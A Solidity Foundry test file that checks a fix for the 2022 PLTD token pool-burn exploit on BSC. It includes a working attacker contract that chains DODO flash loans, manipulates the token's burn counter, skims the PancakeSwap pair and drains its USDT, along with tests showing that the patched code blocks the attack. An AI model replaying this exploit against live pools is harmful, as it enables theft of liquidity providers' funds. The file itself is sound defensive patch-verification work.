// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the PLTD (Plantworld, BSC, Oct 2022) pool-burn drain.
//
// The fix (patch/fix.diff): PLTD._tokenTransfer() still clears the pending `_bron`
// counter on a plain transfer, but no longer burns `_bron` PLTD out of the PancakeSwap
// pair (`_bronTransfer(uniswapV2Pair, _destroyAddress, ...)`) and no longer calls
// `pair.sync()`. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/PLTD.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-PLTD_exp --match-path test/PLTD_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPLTD is IERC20P {
    function bron() external view returns (uint256);
    function _tFee() external view returns (uint256);
}

interface IDVMP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairP {
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IERC20P constant USDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IPLTD constant PLTD = IPLTD(0x29b2525e11BC0B0E9E59f705F318601eA6756645);
IPairP constant PAIR = IPairP(0x4397C76088db8f16C15455eB943Dd11F2DF56545);
IRouterP constant ROUTER = IRouterP(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO1 = 0xD7B7218D778338Ea05f5Ecce82f86D365E25dBCE; // DPPAdvanced (220k USDT)
address constant DODO2 = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A; // DPPOracle  (440k USDT)

/// The DeFiHackLabs attack from test/PLTD_exp.sol (run inline there), moved into its own
/// contract so it can run against both versions. Same calls, same amounts.
contract PLTDAttacker {
    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        PLTD.approve(address(ROUTER), type(uint256).max);
        IDVMP(DODO1).flashLoan(0, 220_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        if (msg.sender == DODO1) {
            IDVMP(DODO2).flashLoan(0, 440_000 * 1e18, address(this), new bytes(1));
            USDT.transfer(DODO1, 220_000 * 1e18);
        }
        if (msg.sender == DODO2) {
            _swap(address(USDT), address(PLTD), 660_000 * 1e18);
            uint256 amount = PLTD.balanceOf(address(PAIR));
            PLTD.transfer(address(PAIR), amount * 2 - 1); // sell-back: _bron = pair PLTD
            PAIR.skim(address(this));
            PLTD.transfer(tx.origin, 1e18); // plain transfer: triggers the pool burn
            _swap(address(PLTD), address(USDT), PLTD.balanceOf(address(this)));
            USDT.transfer(DODO2, 440_000 * 1e18);
        }
    }

    function _swap(address from, address to, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

contract PLTDPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x29b2525e11bc0b0e9e59f705f318601ea6756645.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_252_045);
        vm.label(address(PLTD), "PLTD");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "PLTD/USDT pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(PLTD), code);
    }

    function _reserves() internal view returns (uint256 rPLTD, uint256 rUSDT) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = PLTD, token1 = USDT
        return (r0, r1);
    }

    /// Control: the unpatched PLTD lets the attack drain the pool's USDT.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        PLTDAttacker attacker = new PLTDAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(profit, 24_000 * 1e18, "vulnerable PLTD: the pool's USDT is drained");
        assertLt(USDT.balanceOf(address(PAIR)), 1e18, "pair left with dust USDT");
    }

    /// The patched PLTD: the same attack cannot repay its flash loans, so the whole
    /// transaction reverts and the pool keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 rPLTD, uint256 rUSDT) = _reserves();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairPltdBefore = PLTD.balanceOf(address(PAIR));
        PLTDAttacker attacker = new PLTDAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint256 rPLTD2, uint256 rUSDT2) = _reserves();
        emit log_named_decimal_uint("patched: pair USDT reserve after", rUSDT2, 18);
        emit log_named_decimal_uint("patched: pair PLTD reserve after", rPLTD2, 18);
        assertEq(rPLTD2, rPLTD, "PLTD reserve unchanged");
        assertEq(rUSDT2, rUSDT, "USDT reserve unchanged");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(PLTD.balanceOf(address(PAIR)), pairPltdBefore, "pair keeps its PLTD");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Without the revert: run the attack's middle steps directly (buy, sell-back,
    /// plain transfer) and show the plain transfer no longer touches the pool.
    function test_patched_plainTransferLeavesPoolReserves() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(USDT), alice, 1_000 * 1e18);

        vm.startPrank(alice, alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        PLTD.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(PLTD);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 * 1e18, 0, path, alice, block.timestamp);
        uint256 bought = PLTD.balanceOf(alice);
        assertGt(bought, 0, "buy works");

        // A sell still accrues _bron (50% of the sold amount), as before.
        uint256 bronBefore = PLTD.bron();
        path[0] = address(PLTD);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought / 2, 0, path, alice, block.timestamp);
        assertGt(PLTD.bron(), bronBefore, "sell accrues _bron");
        assertGt(USDT.balanceOf(alice), 0, "sell pays out USDT");

        // The next plain transfer clears _bron but leaves the pool's balance and reserves alone.
        (uint256 rPLTD, uint256 rUSDT) = _reserves();
        uint256 pairPltd = PLTD.balanceOf(address(PAIR));
        uint256 amount = PLTD.balanceOf(alice);
        PLTD.transfer(bob, amount);
        vm.stopPrank();

        (uint256 rPLTD2, uint256 rUSDT2) = _reserves();
        assertEq(PLTD.bron(), 0, "_bron cleared");
        assertEq(PLTD.balanceOf(address(PAIR)), pairPltd, "no PLTD burned from the pair");
        assertEq(rPLTD2, rPLTD, "PLTD reserve unchanged");
        assertEq(rUSDT2, rUSDT, "USDT reserve unchanged");
        uint256 fee = PLTD._tFee(); // plain-transfer fee in percent, as configured on-chain
        assertApproxEqAbs(PLTD.balanceOf(bob), amount * (100 - fee) / 100, 1e6, "bob receives the amount minus the transfer fee");
        emit log_named_uint("patched: plain-transfer fee (%)", fee);
        emit log_named_decimal_uint("patched: bob received PLTD", PLTD.balanceOf(bob), 18);
        emit log_named_decimal_uint("patched: pair PLTD reserve kept", rPLTD2, 18);
    }
}
